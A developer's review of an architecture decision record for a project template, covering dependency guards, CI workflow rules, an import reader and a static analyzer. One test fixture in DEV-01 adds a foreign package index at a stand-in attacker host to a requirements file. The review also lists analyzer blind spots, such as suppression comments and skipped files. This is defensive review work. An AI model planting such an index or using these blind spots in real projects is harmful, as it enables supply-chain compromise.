# Developer review: ADR-0004, checkable architecture (`docs/adr/0004-checkable-architecture.md`, commit `c521d02`), round 1

## Verdict: go, with conditions

The shape is right: declared files, small guards, one pinned tool, and nothing that can write to a platform. Most rules can be built on what's there. Five gaps make the design wrong as written. Two break a hands-free upgrade (I ran the upgrades), two let a guard pass without looking, and one security mitigation names guards that don't do what the table says. Each has a small fix.

**How I checked:** I read the code the ADR touches and PR 70's branch. In scratch copies under `/tmp`, I scaffolded all three stacks from `v3.0.0` and upgraded them to this commit plus the rule 11 and 12 files. I ran Semgrep 1.190.0, prototyped the import reader, and called the Python app in process. **Not checked:** the hosted runner's image, and the host's documentation on who sees the bypass list (the site is blocked from this session). My own reads of the host's rules used a credential that can bypass them, so they say nothing about a read-only token.

## A. Blocking issues

1. **DEV-01: No guard reads the analyzer's lockfile (§2 rule 9, §4 row 2).** The table says a compromised package is stopped by a "Hashed lockfile, 14-day age (`guard:dependencies`, `guard:dependency-age`)". Both guards look in `tools/<name>/` only for `package.json` and `package-lock.json` (`adapters/common/templates/scripts/dependencies.mjs`, `packagesHere()`; `python-service/templates/scripts/dependencies.py:173-179`). Python pins are read only from the root `requirements.txt` (`dependencies.py:192,216`). The Node script has no Python index support at all.
   **Ran it:** I put `semgrep`, `requests>=1` and `--index-url https://evil.example/simple` in `tools/sast/requirements.txt` on both stacks, with `dependencyGuard` on. Node: 7 pass, 0 fail, "0 new lockfile entries". Python: 5 tests OK, "0 new pin(s)". The SBOM has the same gap (`sbom.mjs:156`, `sbom.py:74`), so the analyzer and its packages would be missing from it.
   **Condition:** the ADR says both guards and the SBOM are extended to a hashed Python lock under `tools/*/`, in the Node and the Python scripts. Or the lock's age and hashes are proved once in the playbook's own check, because projects receive it as a sync file, and §4 names that check instead.
   **Test:** the fixture above fails (unhashed, a range, a foreign index), a pin younger than 14 days fails, and a good lock passes and appears in the SBOM.

2. **DEV-02: "No version is written inline" breaks an upgrade, and it has no opt-in (§2 rule 12; "What has to stay true").** Rule 12 is enforced by `guard:workflows`, which is always on, never `null`, and reads **every** file in `.github/workflows/`, the project's own included (`workflows.test.mjs`, `for (const f of FILES)`). None of the five new keys covers rule 12. §9 lists only a project's own version file as its opt-out.
   **Ran it:** a `v3.0.0` agent-bot with one workflow of its own using `node-version: "22"` had 0 failures before the upgrade. After `--apply`: `not ok 106 - guard:workflows: no version is written inline`.
   **Condition:** the assertion covers only workflows the playbook syncs, or it only warns until an opt-in. ADR-0001 rule 3 asks for one of these.
   **Test:** `guard:upgrade`'s fixture gains a project-owned workflow with an inline version, and the check passes with no edit.

3. **DEV-03: The JavaScript reader, as described, passes the violation it's meant to catch, on the shipped file (§2 rule 6).** "Read as text with comments and strings removed" needs the reader to know a regular expression from a division. `cloudflare-supabase/templates/src/core.js:2` is `.replace(/[&<>"']/g, …)`: the quotes inside that pattern open a false string.
   **Ran it:** the straightforward stripper (the comment half is `openapi.test.mjs`'s own `stripComments`) swallows the code after that line. I added `const leak = () => document.title + localStorage.x` to `core.js`, and the forbidden-name search found nothing. With `const q = /["]/;` before it, a static `import x from "./secret.mjs"` disappeared too. The ADR's safety net, "it fails on what it can't read", doesn't fire, because the reader doesn't know it misread.
   **Condition:** either (a) the ADR requires a real tokenizer that handles regular expressions and template literals (with code inside `${}`), and fails on an unterminated string, pattern or template; or (b) it uses a real parser. For (b), Semgrep is already being added for rule 9. Node's own parser is another route: `vm.SourceTextModule` returned the right imports for `bot.mjs` and for my hidden-import case. It needs an experimental flag, reads no TypeScript, and lists static imports only.
   **Test:** the shipped `core.js` plus one `document` use fails and names the line. So do an import after `/["]/`, a forbidden name inside `${}`, and an unterminated string.

4. **DEV-04: The required job skips the new guards when a pull request changes only the files they guard (§2 rules 4, 5 and 7; the diagram's "every pull request").** `scripts/check-scope.sh` calls any change under `docs/` "docs". Check then runs only `docs.test` and `playbook.test` (`ci.yml`, "Docs-only change"; `python-service/…/ci.yml:75`).
   **Ran it:** a commit changing `docs/api/openapi.json`, `docs/architecture/overview.md` and `docs/architecture/tech-stack.md` printed `docs`. A false example, a deleted parts row or an emptied ring cell would merge green, and the next code change would go red instead. `guard:openapi` already has this gap.
   **Condition:** the ADR says `guard:parts`, `guard:tech-stack`, `guard:contract-examples` (and `guard:openapi`) run on a docs-only change: named in that step, or `docs/api/` counts as "full" and the other two live in the docs test.
   **Test:** a workflow test that, for each guard whose input is under `docs/`, its file is in the docs-only step or its path gives "full".

5. **DEV-05: Syncing `platform.yml` turns two of three stacks red on upgrade, and nothing says it's inert (§2 rule 11).** The CI page is a seed file, and a docs test fails when it doesn't name a workflow. Only cloudflare-supabase lets a synced workflow just warn (`docs.test.mjs:129-137`). agent-bot (`docs.test.mjs:129-133`) and python-service (`test_docs.py:185-190`) don't.
   **Ran it:** upgrading `v3.0.0` scaffolds with `platform.yml` added gave agent-bot `not ok 24 - the CI page names every workflow`, python-service `FAIL: test_the_ci_page_names_every_workflow`, and cloudflare-supabase 161 pass, 0 fail. Also, a synced workflow with a schedule starts running in every upgraded project. The ADR puts the *guard* behind `platformDrift`, not the *job*, so a project that never opted in could get a weekly issue about a file it doesn't have.
   **Condition:** the synced-workflow warning is ported to both stacks, and the job stops green, before any host call or issue, when `platformDrift` isn't on.
   **Test:** `guard:upgrade` passes on all three stacks with the file present, and a dry run without the key opens no issue.

## B. Should fix

- **DEV-06: "Every source file" and "source folder" aren't defined (rules 4 and 6).** `src/` also holds CSS and HTML, `scripts/build.mjs` is the project's own code, edge functions live in `supabase/functions` as TypeScript with URL-style imports, and agent-bot's `src/` has no subfolders. State the roots, the extensions, how an exclusion is declared (with a reason), and that zero files read fails. Otherwise "a file in none fails" can't be built, or silently excludes code.
- **DEV-07: The analyzer's defaults hide things the ADR says will fail (rule 9).** Ran with local rules only:
  - findings alone exit 0 without `--error`;
  - `tests/b.js` was skipped by a built-in ignore list, and the JSON's `skipped` was empty;
  - an inline `<script>` in `src/i.html` wasn't scanned;
  - a file `node --check` rejects was listed as scanned with no error, even with `--strict`;
  - a bare `// nosemgrep` removed its finding.

  So the wrapper needs its own expected file list, its own check for a suppression with no reason, a shipped ignore file, and a stated blind spot for HTML and broken files.
- **DEV-08: Nothing says how the analyzer gets a Python on the two Node stacks, or who runs its samples (rule 9).** Their `ci.yml` sets up only Node. The local check "needs nothing installed" and the selftest runs only the local check, so the bad and good samples would run nowhere in this repository. If the samples ship under `tools/sast/`, the project's own scan reports them (it did: `tools/sast/samples/bad.js`). Keep the samples in the playbook and run them in this repository's Check. Install in a virtual environment. Have `guard:workflows` require the step to run unconditionally, as it does for `--age` (`missingGuardRuns`).
- **DEV-09: The analyzer's rules aren't a control file on two stacks, and the obvious fix breaks upgrades (§4 row 1).** Only cloudflare-supabase lists `tools/`. On the others an agent can empty `tools/sast/rules.yml` without the owner's review. Adding `tools/` to their lists fails upgraded projects: it exists there (`tools/api-docs/`), CODEOWNERS is a seed file without it, and scaffolds have `controlFiles: true`. `uncovered()` returned `['tools/']` on both. The same holds for any **new synced script** added to the list. `config/architecture.json` and `config/platform.json` are safe, because an upgrade doesn't bring them. Say that a newly listed path only warns until the project's CODEOWNERS has it.
- **DEV-10: `guard:tech-stack` checks an empty table by default (rule 5).** The seeded table lists packages the project depends on directly. It ships with no rows, and says the tools need none (`common/templates/docs/architecture/tech-stack.md:5`). The technologies that matter for exit cost (hosting, database, runtime) are in the adapter's page, not the project's. Seed those rows, or say what must be listed, and fail on none.
- **DEV-11: "At least one example of a success and an error response" has no answer for a response with no body (rule 7).** The repository's own fixture has a `204` webhook (`cloudflare-supabase/templates/tests/openapi.test.mjs:96`). Exempt responses with no `content`. Say too:
  - whether query parameters such as `limit` count as a request;
  - that the in-process call is compared with the **success** response, and error examples are only checked against their schema;
  - that agent-bot, which serves nothing, registers `none`: "no public endpoint".
- **DEV-12: The measures' inputs aren't where the ADR says (rule 13, rule 12).**
  - "The tag's notes" are the release page's text (`release.yml:216`). The git tag's message is only the project name and version (`release.yml:214`). The tagging step is `continue-on-error` (`release.yml:198`), so both can be missing. Put `Incident: #nn` in the annotated tag's message, and say what an untagged release does to the numbers.
  - The median check duration would mix runs that stop at the draft step and docs-only runs with full ones. Count full runs only, or it measures how often drafts are pushed.
- **DEV-13: The guards' blind spots and false positives aren't stated (rule 6).** §9 says only that odd code "may need rewording".
  - Python: `importlib.import_module` and `__import__` aren't mentioned, while JavaScript's dynamic imports fail. Treat them the same.
  - Names: `const window = 60`, `row.document` and a method called `fetch` all matched in my prototype. `globalThis["fetch"]` can't match once strings are removed. State both, and match only free names, not properties.
- **DEV-14: More than one maintainer needs.** Seven new project guards, each written in Node and again in Python, plus an analyzer with 15 rules. `openapi` alone is 623 lines across four files today. Cuts that lose little:
  - fold `guard:parts` into `guard:layers`: `config/architecture.json` already lists every file, so the overview only has to name each layer;
  - move costs and the unit out of `config/platform.json`. It's a control file with another opt-in, so a monthly cost update would need an owner review and `platformDrift`;
  - ship the measures script only where there's a Release workflow, until another stack asks.

## C. Nice to have

- **DEV-15:** `guard:adr-trace` already leaves an unknown status out of coverage (`LATER`, `docs.test.mjs:152`), so rule 3's work there is only a test. But marking a built ADR "Deprecated" would then drop its coverage, though it's "still in force where used". Hold it to coverage, or say why not.
- **DEV-16:** a project with its own `.node-version` keeps it: drift reports "new upstream, path taken", not "edited" as §9 says. My run kept `20` while the synced workflows moved from an inline `22` to reading that file, so **the upgrade silently changed CI's Node version**. Say so in "After upgrading", or have the script print it.
- Notes with no source from this session: in a public repository, a workflow run's log may be as readable as an issue, so "see the run by hand" may not hide the detail. Rulesets may not be available on a private repository on a free plan, which would leave the platform issue open for good. The security and SRE reviewers should confirm both.

## D. What's good and should stay

- "Couldn't read" is never "matches", no token that can change a platform, and `byHand` as a stated limit.
- Rule 7's checker fails on a schema word it doesn't know. The two served documents use 16 words today, so the list is short. Calling the Python app in process works with no server: `201` and `200`, in the documented shapes.
- Dates that warn and never block. `ops-check.mjs` already has the switch (`blocks: false`), so rule 3 is cheap.
- `QAS-nn` in the existing table: **validate-acceptance** reads "each criterion", and the pattern is one line per stack. The budget figures match PR 70 (300, 296, 287, and 221 for decompose-requirements).
- One pinned analyzer with local rules. The install here was 361 MB, as the ADR says, and scanning needed no network.
- `.node-version` itself upgrades cleanly on all three stacks when the project has none.

## E. Claims in the design that are wrong against the code

| Claim (§) | What the code does | Evidence |
|---|---|---|
| The analyzer's packages are held by `guard:dependencies` and `guard:dependency-age` (§4) | Both ignore a Python lock in `tools/` | DEV-01, run on both languages |
| "An upgrade needs no edit by hand: new guards are inert until the project opts in" (§1) | Rule 12 has no opt-in, and `platform.yml` fails a docs test on two stacks | DEV-02 and DEV-05, upgrades run |
| The reader "fails on what it can't read" (§9) | It misreads the shipped `core.js` and passes | DEV-03, prototype |
| The checks run on "every pull request" (§2, diagram) | A docs-only change runs two test files | DEV-04, `check-scope.sh` run |
| A project's own version file is reported "edited" (§9) | "new upstream, path taken" | DEV-16, upgrade run |
| The tag's notes carry the incident (rule 13) | The tag message holds no notes; the release page does | `release.yml:214-216` |
